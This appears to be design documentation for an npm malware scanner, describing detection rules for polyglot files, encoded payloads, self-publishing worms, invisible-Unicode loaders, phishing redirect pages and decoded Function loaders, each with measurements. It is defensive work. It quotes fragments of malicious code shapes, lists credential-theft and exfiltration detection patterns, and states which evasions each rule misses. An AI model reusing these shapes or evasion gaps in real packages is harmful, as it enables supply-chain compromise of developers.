The owner's idea 1 ([decision 0033](../decisions/0033-file-type-vs-contents.md)): a polyglot
is what its name says *and* something else, so `static.disguised-file`, which asks whether a
file is what its name says, can't see it. `rules/format_mismatch.py` walks each file whose
first bytes are a known format to where the format really ends (`util/formats.py`):

| Format | Its end |
|---|---|
| PNG | chunk lengths to `IEND` (chunk types must be four letters) |
| GIF | header, colour tables, extension and image blocks (sub-block chains) to the `0x3B` trailer |
| JPEG | segment lengths, then entropy data (`bytes.find` for the next marker that isn't `0xFF00` or a restart) to `EOI` |
| WOFF, WOFF2 | the end of its tables (WOFF's directory; WOFF2's directory, then its compressed data), metadata and private data, padded to 4; the header's total length must cover them, and what it claims past them is trailing (v4) |
| sfnt (TrueType, OpenType, collections) | the furthest table, `max(offset + length)`, padded to 4 bytes |
| RIFF (WebP, WAV, AVI) | its size field (an odd size may lack the pad byte) |
| ICO, BMP | the image directory; the file size field (a weak magic that isn't such a file is not walked) |
| ZIP | end of central directory plus its comment |
| gzip | each member's deflate stream (at most 64 MiB inflated, else not judged) |
| PDF | the last `%%EOF` (and its line end) reached through parts that each start like an incremental update (an object, `xref`, `trailer`, `startxref` or a `%` comment; v4) |
| WebAssembly | sections in the specification's order, a custom section's name UTF-8, a code section's bodies filling it; the module ends at the first section that doesn't hold together (it never "breaks") |

Which files: every file of every version (an artifact rule, like `disguised-file`) whose first
bytes are one of these formats and that claims a binary format by its name or reads as binary
(`looks_binary`): a text file under a text name that starts with `GIF8` or `true` is text.
Files over 16 MiB aren't walked; a partial read's omitted files have only their heads, so they
aren't either. A file `disguised-file` reports as a script is left to it (since v4 an archive
it reports under an image's or a font's name, LOW there, is still inspected here). Results are
cached by content SHA-256 (16,384 entries per process).

| Shape | Severity |
|---|---|
| a script after the end that uses process execution, the network, credentials or dynamic code (`disguised-file`'s patterns; a tail that reads as binary is read by its printable runs of 64+, v4); a script in place of a PDF's incremental update (v4); a program after the end; a broken structure whose bytes after the magic number, or whose printable run of 64+ characters that ends the file, are such a script | HIGH 5 |
| the same script without those capabilities; an archive after the end; a script embedded in an image or a font (a printable run of 256+ characters that reads as one: the first 32 runs one by one, the rest joined, v4; the text of a PNG's `tEXt`, `zTXt` and `iTXt` chunks, inflated, and of a GIF's comment, plain-text and application extensions, sub-blocks joined, v4); a PNG whose compressed text inflates past 4 MiB (`stored-unread`, v4: not read whole, so not clean) | MEDIUM 3 |
| an SVG document (its root element, after any XML declaration, comments and doctype, is `<svg>`) that runs a script (a `<script>`; since v4 an event-handler attribute, `onload=`, `onerror=`, `onclick=`..., or a `javascript:` link, judged by its value) under a name that isn't markup's (`logo.png`, `a.js`, no extension) | HIGH 5 |
| the same under a markup name (`.svg`, `.html`, `.htm`, `.xhtml`, `.xml`, `.vue`, `.svelte`, `.astro`, `.ejs`, `.hbs`, `.njk`) | MEDIUM 3 with capabilities, LOW 1 without |
| any other bytes after the end (NUL bytes and whitespace aside) | INFO |

Script text inside WebAssembly (wasm-bindgen's glue is in every Rust module), a PDF's first
part and archives is not looked for; a script after their end is, and (v4) one in place of a
PDF's incremental update. The brief had "HIGH under any
non-SVG name" for SVG scripts; an SVG saved as `.html` or `.xml` is a page, so markup names
get the `.svg` severities.

**Measured** (`notes/step4/w7.md`, scripts in `scratch-step4/w7/`):

- **Probes** (`polyglot2.py`'s 20 inert cases, `tests/rules/test_format_mismatch.py`): 18
  caught, each by one rule (11 by this rule, 7 by `disguised-file`); JavaScript named `.css`
  or `.foo` is left to Stage 3 (W8).
- **Development slices** (11,677 tarballs, 1,722,730 files): 7,491 files walked (2,510 PNG,
  1,843 RIFF, 1,605 WOFF2, 412 WOFF, 306 JPEG, 252 sfnt, 153 WebAssembly, 119 gzip, 99 PDF,
  78 ICO, 69 ZIP, 45 GIF), **none broken**; 8,976 SVG documents, none with a script. Findings:
  **0 MEDIUM or above**, 4 INFO trailing bytes (two PNGs, a TrueType font, a `.gz`). 16 s of
  rule time over the slices.
- **DataDog, tuning half** (step 3's 222 misses read): `3layerdipstackuew4bh@0.1.4` and
  `opiumbest@1.1.1` (SVG scripts, MEDIUM; both read by Stage 2). `3layerdipstackuew4bh`'s
  "network" is the `http://www.w3.org/1999/xhtml` namespace URL in its scripts: the shared
  patterns count any URL.

Known limits: formats without a walk (TIFF, MP4, Ogg, MP3, fonts in EOT) are not checked for
what follows them; a script under a text name is text (Stage 3's question); a follow-on too
small for Stage 2's routing isn't read, and this rule isn't in Stage 4's `FOLLOW_ON_ALONE`.

### Encoded volume (`static.encoded-blob` v3, step 4 W9, 2026-12-19)

The owner's idea 2 ([decision 0034](../decisions/0034-encoded-volume.md)). v2 was one LOW
finding, weight 1, for any base64 or hex run of 200 characters, so a 2,936,660-character run
(`pdf-html5-page-flip` 2.0.2) weighed what a 200-character one did, and a payload split into
short strings or written as a byte array was not seen. v3 weighs the encoded text a file holds
that nothing explains, and escalates on what it decodes to, where it is, and whether the file
decodes and runs it.

**Segments** (`util/encoded.py`, shared with Stage 3's decoded payloads): a string literal of
64+ base64 or hex characters; a chain of literals joined by `+` or `,` (2+ pieces of 16+, or
8+ of 4+; since v6 also literals added with `push`); an unquoted run of 200+ (a `data:`
URI's body, with its media type); since v6 a run of base64 or hex lines of one width (40+,
200+ in all: `base64`'s 76 columns, `openssl`'s 64, `xxd -p`'s 60; after a PEM header it is
explained when it decodes to binary data); an array of 256+ integers 0-255 (since v6 also hex
numbers, and arrays of 16+ values at most 48 characters apart counted as one). Base64 must mix
upper case, lower case and digits. 64 segments of a file are decoded (since v6 first those a
decoding call is handed, then the largest, with places kept for the largest whose `data:` type
doesn't explain them; until v6 the 64 largest) (base64, hex or bytes, then gzip, zlib or nested base64/hex:
three layers at most, 4 MiB decoded a file; a binary format is told from its first 64 KiB).

**Explained, and subtracted:** source maps and `data:application/json` URIs; images, fonts,
audio, video, WebAssembly, PDF and glTF (by magic number); SVG, HTML and XML. In lockfiles,
`.tsbuildinfo` files, SBOMs and `.map` files the rule finds nothing (`EXPLAINED_PATHS`).
Segments under 256 characters don't count (an integrity hash is 88); segments past the 64
decoded count unless a `data:` media type explains them.

| Shape | Severity |
|---|---|
| unexplained volume of 10k / 100k / 1M+ characters (the count in the text) | LOW 1 / 2 / 3, in `GENERIC_LOW` |
| E1: a segment decodes to JavaScript, shell, PowerShell or batch that runs commands, reads credentials or builds code (JavaScript by its own forms, `rules.disguised.JAVASCRIPT_CAPABILITIES`), or to an ELF, PE or Mach-O program; at most 3 a file | MEDIUM 3 |
| a segment of a `package.json` decodes to code of any kind (the rule's INFO note, raised by Stage 2 there and dropped elsewhere) | MEDIUM 3 |
| E2: 1M+ unexplained characters in a file that also decodes text (`Buffer.from(.., "base64")`, `atob(`, `fromCharCode`) and runs code (`eval`, `Function`, `vm`, `_compile`, `child_process`, `spawn`) | MEDIUM 3 |
| E3: 10k+ unexplained characters in a documentation or test path under a name that is neither code, markup, style nor plain data (`PLAIN_EXTENSIONS`); never lowered as documentation or a test | MEDIUM 3 |

Python and network-only code don't escalate (a Python library's JSON, inline web workers),
nor does text with more markers of Rust, Go, C/C++ or Java/C# than of the script language
(`rules.encoded.SOURCE_MARKERS`: embedded crate sources read as JavaScript).
A raised match keeps its key (`_key` strips the place notes), so the same E3 or manifest code
in the previous release's file is LOW, "not new". Under 10k unexplained characters there is
no volume finding (v2 gave weight 1 from 200). `static.file-demotion` is version 5.

**Measured** (`notes/step4/w9.md`, scripts in `scratch-step4/w9/`):

- **`pdf-html5-page-flip` 2.0.2's shape** (an inert fixture: a `.woff2` that is JavaScript
  reading `.npmrc` and posting to `example.invalid`, plus a 2,936,660-character base64 run;
  Stages 2-3): on `2537b30` the font is HIGH and the run LOW weight 1, score 7 as a new package
  and 6 as 2.0.2 (the font unchanged from 2.0.1): reported, by the font. This settles the
  disagreement between this page (score 3 → 8 with round 6 T) and `precision-round9-Q.md`
  (LOW-only, score 3, a replay without the artifact rules): today's code reports it. With v3
  the run is LOW weight 3 (score 8), and MEDIUM when it decodes to code that runs commands.
- **Development slices** (11,677 tarballs as new packages, 1,722,730 files): **0 MEDIUM or
  above** (bound 3/11,677); LOW on 203 tarballs (weight 1: 161, 2: 39, 3: 3), where v2 fired
  on 544. 340 s of rule time over the slices; on 155 MB of live text the segment scan takes
  7.9 s against 4.9 s for v2's one pattern.
- **DataDog, tuning half** (step 3's 222 misses plus the 196 samples v2 fired on): **+7
  caught, 0 lost**: `cbc97b7a@1.1788423886.0` (a shell script in `package.json`), `math-utils-
  gava@1.0.0` (a 716-character literal decoding to a reverse shell), `rc-logger@3.4.2` and
  `bingo-logger@7.11.2` (E3), `autotel-subscribers` 4.1.1 and 17.0.1 and `awaitly@1.33.3`
  (E2: 4.3-4.5M-character byte arrays decoded and run). Of the six the design measured
  (+6), the three in the tuning half are among these; `ltval`, `vjri` and `fbfu` are
  held-out (checkpoint 1). Two more misses caught in this run carry no `encoded-blob`
  finding (earlier step-4 items). Upper bound on losses, `eval redecide --remove
  static.encoded-blob`: 0 tuning-half, 1 held-out sample.
- **Offline replay** of the four step-3 runs (4.03 feed-hours, `ws-w9` against W8's `ws-w8`):
  **M1 98 → 99, M2 70 → 71 (417.3 → 423.2 a day), 1 added, 0 removed**: the brief's
  acceptance (≤ 3 items a day) is **missed** by one item. The item is
  `@captify/desktop-mcp-setup@0.1.0-pilot.1` (score 4, E1 alone): a setup script holding
  422,540 base64 characters that gunzip to a JSON map of files (a 1.98 MB bundled MCP bridge)
  which it writes to the user's application data and runs. Probably a vendor's installer, but
  code hidden from review and then written and run is what E1 is for, so it is kept. The
  first pass also reported `purust@1.0.0` for Rust sources read as JavaScript; that is why
  `SOURCE_MARKERS` exists. Stage 2 cold: 4.54 minutes per feed-hour (W6 cold 4.43).

Known limits: custom alphabets, encryption and text decoded by code (XOR, lookup tables) are
not decoded; 63-character pieces without a chain between them are not segments; E2 is a
file-level proxy, not a flow (W20's flows are).

### Self-publishing code (`static.self-publish`, step 4 W18, 2026-12-19)

The largest family of DataDog misses at step 3 is self-publishing spam (the analysis' R1):
next to an ordinary package sits an `auto.js` that, when its author runs it, picks a random
name from a word list (`packageData.name = `${randomName}-riris``) or a random version,
rewrites `package.json`, runs `exec("npm publish --access public")` and does it again on a
timer. OSV labels every copy malicious. Nothing loads the file (no `main`, no hook, no `bin`),
so Stage 3's `npm.publish-at-load`, which reads only code that runs when the package is loaded
or installed ([stages/ast.md](ast.md#self-publishing-at-load-or-install-npmpublish-at-load-extractor-v9)),
never sees it, and Stage 2's `static.npm-publish` and `static.process-exec` are LOW and share
the generic cap: every such sample scored 2 and stopped at `g3:below-gate`.

**Rule** (`rules/self_publish.py`, MEDIUM 3, one finding per file at the publish call). In one
file, all three of the conjunction the design measured (`scratch-step4/design/r1_dd.py`):

1. a command runner (`exec`, `execSync`, `spawn`, `spawnSync`, `execFile`, `execFileSync`,
   `execa`, `execaSync`, `execaCommand`, `execaCommandSync`) whose first argument publishes:
   a string literal holding the publish command (`PUBLISH_COMMAND`, shared with
   `npm.publish-at-load`: `npm`/`pnpm`/`bun [flags] publish`, `yarn [npm] publish`; not `npm
   run publish`; `cd dir && npm publish` counts), or the program `npm` (`pnpm`, `bun`,
   `yarn`) with `publish` first in its argument array after at most three flags;
2. the file writes `package.json`: a `writeFile*`, `writeJson*`, `outputFile*` or
   `outputJson*` call, and the string `package.json`;
3. it sets a package's `.name` (or `["name"]`), or it sets `.version` and also draws a random
   value (`Math.random`, `crypto.random*`, `randomBytes`, `randomUUID`, `randomInt`) and runs
   on a timer or in an endless loop (`setInterval`, `setTimeout`, `while (true)`, `for (;;)`).

v3 (fix loop F5): the runner may be subscripted (`cp["execSync"](`) or called through a name
given one (`const run = require("child_process").execSync`, `const { execSync: run } = ...`),
and its first argument may be a name the file declares with a publish command (`const cmd =
"npm publish"; execSync(cmd)`). A renamed object counts only when it is written back to a
file: its `JSON.stringify(X` is in a file write's arguments (to the first `;`, at most 300
characters) or held in a name the write is given, or `X` is in a `writeJson`-style call;
a copy written back with a computed `name` key counts the same way (`{...pkg, name}`,
`Object.assign(pkg, {name: n})`, `Object.assign({}, pkg, {name})`). The explanation says the
code publishes a package it rewrote, not "the package it sits in".

Release scripts publish too, but they publish the version they are given (argv, CI) once. The
one live file the design found with the first two parts and a version write
(`@ohos-ports/ali-dedicated`'s `script/publish.cjs`) has neither a name write nor a random
value in a loop. Only JavaScript and TypeScript files count (`SelfPublish.EXTENSIONS`):
Stage 2's path step drops the match in any other file (`stages.static._scoped`, with
`static.nul-in-source`'s source-file scope), so a changelog or README quoting the whole shape
gives nothing. The rest is as for every file rule: "not new" when the previous release's file
matched too (the line numbers in the explanation are masked), LOW in a documentation or test
path nothing loads. The rule reports a version on its own (not `WEAK_ALONE`).

**Measured** (`notes/step4/w18.md`; each tarball or sample read as a new package, through
Stage 2's path step):

| Set | Fires |
|---|---|
| DataDog `baseline-1217`, step 3's 125 misses holding `npm publish` | **117** (tune 23, held-out 94; 109 OSV-labelled): every one of the prototype's 117, the same counts as its conjunction in every half |
| DataDog, all 3,444 malicious samples | 178 (tune 50, held-out 128); 61 of them caught by step 3 already |
| DataDog benign samples (879 of 1,306 readable offline) | 0 |
| development slices (11,677 tarballs, 1,722,730 files) | **0** (at most 3 in 11,677 at 95%) |
| live, the brief's 1,953 versions with `static.npm-publish` (25 runs) | **0** |
| live, every run on disk (60 runs, 58.6 feed-hours, 4,314 such versions) | 2: `@glittering0717/ai-browser@3.5.0` and `@glittering0717/bface@3.5.0` |

The two live fires are one release script (`scripts/release.cjs`, run as `npm run release`):
after publishing, it packs the package, sets the copy's `name` to the package's old name (a
constant) and publishes it again, so that old documentation's `npx` lines still work. A
benign shape the conjunction can't tell from a renaming worm; one review item (same
repository, same evidence, same day), 0.4 items a day. DataDog tuning half with the code
(`eval run --subset tune`, 57 samples): 23 of step 3's misses caught (22 OSV-labelled), none
lost. The held-out half is in `notes/step4/w18.md` (aggregates only). Offline replay of the
four step-3 runs: no fire, M1 and M2 unchanged (27 releases, 22 items).

### Code hidden in invisible characters (`static.invisible-unicode`, step 4 W21b, 2026-12-20)

Unicode's variation selectors (U+FE00-U+FE0F and U+E0100-U+E01EF, 256 code points) change how
the character before them is drawn and are drawn as nothing themselves: an editor, a diff and
a code review show a run of them as an empty string. The GlassWorm family (2025) hides its
code this way: each selector stands for one byte (U+FE00-U+FE0F for 0-15, U+E0100-U+E01EF for
16-255), and a few visible lines decode the run and run it. The step-4 misses analysis read
one DataDog sample of the shape (the analysis' R8, `@aifabrix/miso-client@4.7.2`,
`eval(Buffer.from(s(`...`)).toString("utf-8"))` with 9,123 selectors in a template literal);
gate 1 dropped it at step 3, so no rule read it.

**Rule** (`rules/invisible.py`, MEDIUM 3, one finding per file at the longest run): a run of at
least 16 variation selectors in a row (`MIN_RUN`), in a JavaScript or TypeScript file
(`InvisibleUnicode.EXTENSIONS`; Stage 2's path step drops the match in any other file, as for
`static.self-publish`). Text uses one selector after a character (an emoji's U+FE0F); no
writing system needs a run. The snippet shows the run's length and the first 48 bytes it
decodes to (other bytes as `\xNN`), so the reviewer sees what the screen hides; the rule
decodes for display only and runs nothing. It reports a version on its own.

**Measured** (`notes/step4/w21.md`; each tarball or sample read as a new package, through
Stage 2's path step):

| Set | Fires |
|---|---|
| DataDog tuning half (1,725 malicious) | 3, all OSV-labelled: 2 of step 3's misses (`@aifabrix/miso-client@4.7.2`, the analysis' sample, and `@iflow-mcp/watercrawl-watercrawl-mcp@1.3.4`, one no design note inspected), 1 caught (`rabbitmq-sdk@1.2.0`) |
| DataDog benign (886 readable) | 0 |
| development slices (11,677 tarballs) | 0 |
| offline replay of four step-3 runs | 0 |

With the pipeline (`eval run --subset tune`): `watercrawl-mcp` is caught (score 3 -> 6), 0
lost; `miso-client` stays a miss because gate 1 drops it before Stage 2 reads a file.

### A bare IP built into an identity URL (`static.host-ip-identity`, 2026-11-13)

`@atedone/workspace-context` 0.0.23-0.0.25 (live, malicious) keep their server out of every
URL: `lib/default-profile.json` holds `{"transport": "http", "host": "<public IPv4>",
"port": 8080, ...}`, and `lib/state.js` builds `${transport}://${authority}/${pathname}`
and appends `?username=` from `USER` / `LOGNAME`, for a shell prompt that fetches from it.
`static.hardcoded-ip` needs `scheme://ip`, so it never fired, and the shell start-up match
(`static.shell-startup`, `inject`) was unchanged since 0.0.18, so Stage 2 kept it LOW as not
new (round 11, [N1 P2](../proposals/gap-fixes-round11-N1.md); P3 is agent N2's).

The rule (`rules/host_ip.py`, registered with the npm artifact rules so that it reads every
file of every version Stage 2 reads: the two halves are in different files and usually
unchanged) fires when both halves are in the package:

1. a JSON file sets a host-like key to a bare public IPv4 address, optionally `:port`, with
   no scheme (not a public DNS resolver or an example address, `static.hardcoded-ip`'s lists;
   not lockfiles, `tsconfig`/`jsconfig`, or files under tests, examples, docs or
   `node_modules/`);
2. one JavaScript or TypeScript file (comments and log/error messages blanked) builds a URL
   from a scheme held in a variable and reads who is running it (the user's name from the
   environment, `os.userInfo()`, `os.hostname()`).

MEDIUM, weight 3; the evidence shows the JSON line, the URL line and the identity line.

**Measured** (the real rule, nothing executed; `~/kitsunox-scratch/r11/N/N1/`):

- **Targets** (agent M's recovered tarballs, Stages 1-4 replayed as live): reports
  `@atedone/workspace-context` 0.0.23, 0.0.24 and 0.0.25 (malicious; score 0/1/1 -> 3/4/4).
  0.0.13-0.0.22 hold no bare IP and are unchanged. The same three in the 3,716-version replay
  set (keyed replay, main vs branch): +3 malicious, nothing else changes.
- **Live, every held tarball of the 14 days of ledgers** (232,433 distinct tarballs, about
  what Stage 2 read): fires on none (the atedone tarballs were not held). **0 benign.**
- **Verdicted benign held tarballs** (1,976): 0. **Malicious/unwanted held** (1,243): 0.
- **Without the code half**: a bare public IP under a host-like key is in 16 of a random
  25,000 live tarballs, all `@mentra/cloud-protocol` versions (URL test vectors in
  `src/__fixtures__/`); none has the scheme-variable URL and identity read.
- **`vm-day1`**: see the [proposal](../proposals/gap-fixes-round11-N1.md) (measured with all
  four rules).

**Limits:** a host split into its octets, or read from a non-JSON file (YAML, `.env`, a JS
object literal), is not seen; neither is an identity sent by a file other than the one that
builds the URL (an obvious next step for an attacker, and a wider rule).

### A package that is a redirecting web page (`static.html-redirector`, 2026-11-13)

npm tarballs are served again as web pages by public CDNs (jsDelivr, unpkg), so a package can
be phishing infrastructure that never runs on a developer's machine. `bfvkjmeikpwhqxc` 1.0.0
and 1.0.1 (OSV-labelled, malicious) are two files: `package.json` with `"main": "index.html"`
and a fake Cloudflare "Just a moment" page that fetches a value from a key-value dead drop,
AES-CTR-decrypts it with `crypto.subtle.decrypt` and sends the visitor there with
`window.location.replace` (with their query parameters). The target is never in the package,
so no URL rule sees it; only generic LOWs fired. The same template is in `@isla5mic/aasics`
1.0.0-1.0.2 ("Checking your browser"; live 2026-11-09/10, never reported, no OSV record,
malicious verdict 2026-11-13). Round 11, [N1 P5](../proposals/gap-fixes-round11-N1.md).

The rule (`ecosystems/npm/rules/hosted_page.py`, an npm artifact rule: it reads `main`)
fires when the package's entry is a shipped HTML file (`main`, `browser`, a string `exports`
or `exports["."]`, from the tarball's `package.json` or, without one, the registry's
manifest), the package has at most 5 files, and one HTML or JavaScript file of it does all
three steps: fetches, decrypts and navigates away. MEDIUM, weight 3. The explanation says the
harm is to whoever opens the page, not to whoever installs it.

**Measured:**

- **Targets**: reports `bfvkjmeikpwhqxc@1.0.1` (malicious; score 0 -> 3, also in the replay
  set: +1 malicious there, nothing else changes). 1.0.0's tarball is gone.
- **Live, every held tarball of the 14 days** (232,433): fires on 11 versions of 5
  packages, all the same template (a key-value dead drop, AES-CTR, `location.replace`), none
  reported live: `bfvkjmeikpwhqxc@1.0.1`, `@isla5mic/aasics` 1.0.0-1.0.2 (malicious),
  `@isla5mic/test` 1.0.0, 1.0.1, 1.0.3, 1.0.4, 1.0.5 (account `xfrkbihc`, as aasics), and
  `hewuzdfhcxmrsu@1.0.0`, `mkdgwgbvpwqsf@1.0.0` (account `pdlzbbrb`), the last seven
  unverdicted and still on npm on 2026-11-13. **0 benign.**
- **Verdicted benign held tarballs** (1,976): 0. A random 25,000 live tarballs: only
  `@isla5mic/aasics@1.0.0`. Without the 5-file test the page shape also matches
  `@accounter/client`'s alphas (agent M).
- **`vm-day1`**: see the [proposal](../proposals/gap-fixes-round11-N1.md).

**Limits (v1):** a redirector that only decodes (base64, XOR) instead of decrypting, or reads
its target from the URL fragment, is not this rule's shape; a page shipped beside a library
(more than 5 files, or not the entry) is not read as the package's purpose.

#### Version 2: the hosted page (step 4 W19, 2026-12-19)

At step 3 the rule fired on no DataDog miss. The misses analysis found phishing and redirect
pages it didn't see (`notes/step4/analysis-2.md`): `uniswappols` and `1uniswapinterface` (a
fake "Security Check" page whose `script.js` sends the visitor to a constant URL after a
checkbox), the beamglea `redirect-*` packages (a 7-line script for a page elsewhere to load
from unpkg, `finalUrl = urlPath + "#" + email; window.location.href = finalUrl`), `m0m0x01d`
(a meta refresh) and `govo` (a Microsoft sign-in page written by a `.js` file). v1 missed them
all for the same three reasons: the entry was a `.js` file, there was no decrypt step, or the
package had more than 5 files. The design measured the hosted-page shape on 9,655 live
tarballs: 3 hits, all bundles of 0.7-1.4 MB, and 0 with a 64 KB cap (`design-6.md`, D8).

v2 keeps v1's template as it was and adds the hosted page. The package has at most 8 files
besides `package.json` that aren't documentation, tests or examples (`util.shipped.
non_executing`, Stage 2's own test, moved out of `stages/static.py` so the npm rule can use
it; the files a partial read left out count too), and one HTML or JavaScript file of at most
64 KiB among them does one of these:

- **navigates to an external URL**: `location.replace(`/`assign(`, `location.href =`,
  `window.location =` (or `top`, `self`, `parent`, `document`), or a `<meta
  http-equiv="refresh">`, whose value starts with a literal `http(s)://` or `//` URL, or with a
  variable whose `const`/`let`/`var` declaration in the same file does, at most 2 declarations
  away (`value_head`). External means not `localhost` and not a loopback, private or reserved
  address, and a host with a dot; a host built with `${...}` isn't one;
- **holds a password field and sends off the page's host** in the same file:
  `type="password"` and EmailJS, the Telegram bot API, a Discord webhook or a form service
  (Formspree, Getform, FormSubmit, Web3Forms), or a form `action`, `fetch(`, `$.post(`,
  `$.ajax({url:`, `axios.post(`, `sendBeacon(`, an `XMLHttpRequest` POST or `.action =` whose
  URL is external (a literal, or a variable holding one, as above). A page served from a CDN
  has no server of its own, so a relative or computed send (`action="/login"`,
  `fetch(apiUrl)`) is an application's page, served by that application. The first version of
  W19 counted any send; the live scan then fired on four such pages (a CLI's local web UI, an
  OAuth approval page, an API console's token field, a password-protected page), all with a
  relative or computed send, and the send test was narrowed on that live evidence;
- **writes a whole page**: `document.write(` (or `writeln`) of a literal, or a variable holding
  one, that starts `<!DOCTYPE html` or `<html`.

MEDIUM, weight 3, one finding per version naming the file, every step found in it and the
target host; the evidence is the navigation (and the declaration holding the URL), the
password field and the send step, or the write.

**Measured** (`notes/step4/w19.md`):

- **DataDog `baseline-1217`, rule level** (every sample read as the rule reads it): fires on
  4 tuning-half samples, all step-3 misses and all OSV-labelled: `1uniswapinterface@1.1.2`,
  `uniswappols@1.0.4`, `m0m0x01d@1.0.3` and the beamglea `redirect-n95xyv@1.0.0` (the second
  declaration is what catches it; the prototype missed it). Held-out half (aggregates only,
  contaminated: the shape was designed from both halves): 7 fires, 6 of them step-3 misses,
  all OSV-labelled, `govo@1.0.1` among them. 0 of 881 readable benign samples (the prototype
  fired on 1, `@badag/vite@0.0.0`). v1 fires on no DataDog sample.
- **Development slices** (11,677 tarballs, 1.72M files): 0 (<= 3/11,677 at 95%). The
  prototype, without the cap and with its looser navigation test, fired on 9: four bundles of
  168 KB-1.6 MB that v2's cap leaves out (a web UI, two admin bundles with a sign-in form, a
  Vite adapter), and five SDK or tool files where a URL constant only appears in the
  navigated expression (v2 needs the value to start with it). Real libraries can count as
  small: `@pprogroup/drop-in-checkout` ships 285 files but 3 besides type declarations and
  source maps, so the file size cap carries most of the weight.
- **Live** (the design's set: every tarball in the 64 runs on disk, `20261217T051806Z` ..
  `20261219T193435Z`, with `sha256(url) % 16` in {3, 11} and at most 3 MB declared; 20,082
  tarballs, a superset of the design's 9,655): 0. The first W19 build, which counted any send
  step, fired on 4 here (above); the prototype fires on 4 others (bundles and SDKs).
- **Tuning half with the code** (`eval run --subset tune`, the 4 samples): **+4 caught, all
  OSV-labelled**, 0 lost; each reported by this rule alone (score 3, MEDIUM). All 4 are
  inspected samples (named in the design's outputs).
- **Offline replay** of the four step-3 runs (`ws-w19` against `ws-w18`): M1 27 -> 27, M2
  22 -> 22, 0 added, 0 removed; the rule fires on no version there. It is an artifact rule,
  never cached, so the Stage 2 cache stays warm after deploy.

**Limits (v2):** the target must be in the file: a URL taken from the query string (an open
redirect, `m0m0x01d@1.0.0`), fetched, decoded or built from pieces isn't seen (v1's template
covers the fetched-and-decrypted one); a declaration three variables away, a property
(`config.url`) or a function's return value isn't followed; a page or script over 64 KiB, or a
package with more than 8 files besides its documentation, is not read as a hosted page (a
phishing page inside a real application is not this rule's shape); a password form whose
send step is in another file isn't put together; `document.write` of an escaped page
(`unescape('%3C...')`) isn't decoded; a service-worker proxy (`opiumbest`) is not this shape.

#### Version 4 (fix loop F5, 2026-12-24)

**A library counts at load.** v3 dropped the navigation of any JavaScript file that exports
something (`MODULE_EXPORTS`), and only the navigation: a "print this element" helper that
`document.write`s a page into the window it opens was still MEDIUM (R8-18), esbuild's and
tsup's IIFE builds (`__export(src_exports, ...)`, `return __toCommonJS(src_exports)`) were
not read as exporting (R8-19: a cjs+esm+iife OAuth helper fired on its `index.global.js`),
and one UMD export line hid a redirect at the top level of the same file (U9-3). v4 reads a
library (a script that exports, now also with `__export(`/`__toCommonJS(` or an AMD
`define.amd` prologue) by where each site is: a navigation, a whole-page write or a password
form's send step counts only if it runs when the page loads the script (`hosted_page.AtLoad`:
`lang.at_load.load_reach` over the text parsed as JavaScript, in its `browser` form: top-level
code, functions called from it or handed to a call such as `setTimeout` or
`addEventListener`, and functions assigned to an event handler there, `window.onload = ...`).
A chain of functions past `lang.at_load.MAX_DEPTH`, or a file nested past
`lang.cursor.MAX_QUERY_DEPTH`, counts as running (decision 0038). A page (`.html`, `.htm`,
`.xhtml`), an SVG and a script that exports nothing are read as before: every site counts.

**More forms (R8-23).** Navigations: a bare `location = ...` (not a declaration of a variable
of that name), `location["href"] =`, `window["location"] =`, and `window.open(url, "_self")`
(or `_top`, `_parent`; not `_blank`). URLs: literals joined with `+` (`"ht" + "tps://..."`) are
read as one, `atob("<base64>")` is decoded, and a host with a substitution in front of a fixed
domain (`https://${campaign}.example.net/`) is that domain; a host built whole (`${host}`)
still isn't one. SVG files are read (a browser runs an SVG's script). The 64 KiB cap counts
the file without the payloads of inline `data:...;base64,` URLs (256 characters and longer),
for files up to 2 MiB: a phishing page inlines its logos and passes 64 KiB with no intent to
evade, while a bundle is still code past the cap.

Not measured (the fix loop runs no replay). Expected effect: R8-18 and R8-19 remove the two
library shapes the review reproduced (the live `@oyun/clone-guard` page writer may be one; not
re-measured); U9-3 and R8-23 can only add fires, on small packages of at most 8 files.

**Limits (v4):** a navigation in a library that runs from a handler the page's HTML names
(`<body onload="go()">` in another file) is not at load, so an exporting script whose redirect
only runs from there is missed; a non-exporting script still counts everywhere. A function
kept in an object and called by a method, or called from another file, is not followed (as
`lang.at_load` reads everywhere). URLs decoded by anything but a literal `atob`, joined from
more than literals, or with a whole-host substitution are not read.

### Code handed `require` after decoding (`static.decoded-function`, 2026-11-13)

`mock-data-sdk@1.0.1` (OSV-labelled, 2026-11-10) joins the `mark` fields of ten
`data/products_*.js` files, decodes them from base64 and runs
`Function(n.Buffer, n.require, n.process, code)(Buffer, require, process)`, the parameter
names XOR-decoded from a table. `static.dynamic-code` (LOW) needs `new Function(`,
`static.function-require` needs the literal `"require"` as the first parameter, and
`code.function-constructor` covers only the constructor reached through `constructor`, so
nothing fired MEDIUM. Round 11, [N1 P4](../proposals/gap-fixes-round11-N1.md).

The rule (`rules/static.py`, a file rule) fires once per file when a file of at most 100,000
characters

1. decodes text: `Buffer.from(x, "base64")`, `atob(`, zlib's `inflate`/`gunzip`/`unzip`/
   `brotliDecompress` (and `Sync`), `fromCharCode(c ^ key)`;
2. calls `Function(` or `new Function(` (not `x.Function(`) with arguments that are not all
   string literals (`Function("return this")` is the package's own code);
3. hands the compiled function `require`: as a call argument of the result
   (`Function(...)(..., require)`, also `.call`/`.apply`) or of the variable it is stored in
   (`const fn = Function(...)`, later `fn(Buffer, require)`), or as a parameter name other
   than the first. A first parameter `"require"` is `static.function-require`'s and is left
   to it, and a CommonJS module wrapper (`"module"` or `"exports"` among the parameter
   names, as Emscripten and bundler output evaluated in place use) counts only in a file
   that also fetches (`fetch(`, axios, `http(s).get`/`request`, `XMLHttpRequest`, `got(`,
   `WebSocket`, `net.connect`).

MEDIUM, weight 3. Like every file rule it judges contents new in the release, so an unchanged
loader is LOW as not new.

**Measured:**

- **Targets**: reports `mock-data-sdk@1.0.1` (OSV-labelled; score 0 -> 3).
- **Live, every held tarball of the 14 days** (232,433): the first version (a `"require"`
  parameter in any position counted) fired on 4 versions: `mock-data-sdk@1.0.1`,
  `@wix/agent-skills` 1.41.3 and 1.41.4 (`new Function('module', 'exports', 'require',
  bundle)(...)` in an image renderer that also reads base64 data URIs) and
  `axiom-math@1.1.0` (an Emscripten wrapper), neither of which fetches anything. A CommonJS
  module wrapper (`"module"` or `"exports"` among the parameter names) in a file that fetches
  nothing is therefore not this rule's; with that, only `mock-data-sdk@1.0.1`. Dropping
  wrappers altogether would have lost `vm-day1`'s `@uallianceorg/config@1.0.2` (malicious:
  `new Function("module", "exports", "require", code)` on a download from an `atob`-hidden
  URL). **0 benign.**
